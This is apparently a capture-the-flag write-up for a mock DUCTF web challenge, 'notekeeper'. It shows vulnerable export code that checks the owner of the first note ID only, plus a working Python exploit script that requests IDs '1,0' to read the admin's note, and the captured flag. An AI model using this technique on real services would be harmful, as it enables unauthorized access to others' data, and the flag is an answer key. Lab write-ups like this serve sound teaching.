---
title: "notekeeper"
ctf: "DUCTF 2026 Mock"
date: 2026-10-22
category: web
difficulty: medium
points: 500
flag_format: "DUCTF{...}"
author: "ductf"
---

# notekeeper

## Summary

The note-export endpoint has broken object-level authorization: it checks the
owner of only the first requested note ID, then returns all existing requested
notes. An authenticated user can therefore prepend one of their own notes to
the administrator's note ID (`0`) and obtain the flag.

## Solution

### Step 1: Locate the incomplete authorization check

The supplied source seeds the flag in note `0`, owned by `admin`:

```python
NOTES = {0: {"owner": "admin", "title": "launch codes", "body": FLAG}}
```

`GET /export?ids=...` verifies only `ids[0]` before constructing its response.
The list comprehension that follows serializes every requested ID without
checking each note's owner:

```python
first = NOTES.get(ids[0])
if not first or first["owner"] != user:
    return self.send(403, "not your note", "text/plain")
out = [dict(id=i, **NOTES[i]) for i in ids if i in NOTES]
```

### Step 2: Export an owned note followed by the admin note

Log in as any permitted name, create a note (which becomes ID `1` in a fresh
instance), and request IDs `1,0`. The first ID passes the authorization check;
ID `0` is included in the exported JSON.

```python
import requests

BASE = "https://notekeeper-5e7a165831dc.inst.mock.ductf.com"

session = requests.Session()
session.post(f"{BASE}/login", data={"name": "audit"}, allow_redirects=False).raise_for_status()
session.post(
    f"{BASE}/notes",
    data={"title": "owned", "body": "proof"},
    allow_redirects=False,
).raise_for_status()

response = session.get(f"{BASE}/export?ids=1,0")
response.raise_for_status()
print(response.json()[1]["body"])
```

Output:

```text
DUCTF{expoR7_0nlY_cHecks_7He_f1rs7_Note_id}
```

## Flag

```text
DUCTF{expoR7_0nlY_cHecks_7He_f1rs7_Note_id}
```
